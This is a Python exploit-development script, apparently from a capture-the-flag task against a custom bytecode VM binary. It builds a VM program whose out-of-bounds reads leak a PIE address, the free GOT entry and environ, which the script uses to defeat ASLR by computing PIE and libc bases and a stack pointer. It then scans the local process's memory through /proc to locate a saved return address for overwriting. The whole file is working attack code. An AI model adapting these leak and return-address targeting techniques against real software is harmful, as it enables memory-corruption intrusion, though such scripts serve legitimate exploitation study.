import sys, struct
sys.path.insert(0, "/tmp/ob")
from obasm import Program, DSO_HANDLE, FREE_GOT, offset_for_pie_addr, offset_for_abs_addr
from harness import Local

FREE_OFF_LIBC = 0xa52d0
ENVIRON_OFF_LIBC = 0x222200

p = Program()
p.ldimm(1, 0xFFFFFFFFFFFFFFFF)
p.obj(0, 1)
off_dso = offset_for_pie_addr(DSO_HANDLE, 0)
p.ldimm(2, off_dso)
p.rd(5, 0, 2)
p.out(5)
off_free = offset_for_pie_addr(FREE_GOT, 0)
p.ldimm(2, off_free)
p.rd(6, 0, 2)
p.out(6)
p.inp(2)
p.rd(7, 0, 2)
p.out(7)
p.inp(3)   # keep blocked
p.halt()

h = Local()
try:
    h.send_program(p.buf)
    banner = h.banner()
    dso = h.out_u64()
    pie_base = dso - DSO_HANDLE
    free_leak = h.out_u64()
    libc_base = free_leak - FREE_OFF_LIBC
    environ_abs = libc_base + ENVIRON_OFF_LIBC
    off = offset_for_abs_addr(environ_abs, pie_base, 0)
    h.send_u64(off)
    stackptr = h.out_u64()
    print("pie_base:", hex(pie_base))
    print("libc_base:", hex(libc_base))
    print("stackptr (envp[0] loc):", hex(stackptr))

    target_retaddr_val = pie_base + 0x1b1a   # run_vm's saved return address (call site at 1b15, ret=1b1a)
    print("looking for run_vm retaddr value:", hex(target_retaddr_val))

    # read /proc/pid/maps to find stack bounds
    maps = open(f"/proc/{h.p.pid}/maps").read()
    stack_lo = stack_hi = None
    for line in maps.splitlines():
        if "[stack]" in line:
            lo, hi = line.split()[0].split("-")
            stack_lo, stack_hi = int(lo, 16), int(hi, 16)
    print("stack range:", hex(stack_lo), hex(stack_hi))

    with open(f"/proc/{h.p.pid}/mem", "rb") as mem:
        mem.seek(stack_lo)
        data = mem.read(stack_hi - stack_lo)
    found = []
    for i in range(0, len(data) - 8, 8):
        val = struct.unpack_from("<Q", data, i)[0]
        if val == target_retaddr_val:
            addr = stack_lo + i
            found.append(addr)
    print("found run_vm retaddr at stack offsets:", [hex(a) for a in found])
    for a in found:
        print("  addr", hex(a), "delta from stackptr(envp[0]):", hex(a - stackptr), "(signed:", a - stackptr, ")")

    # also scan for ANY qword pointing into pie_base range (for context) near found locations
finally:
    h.close()
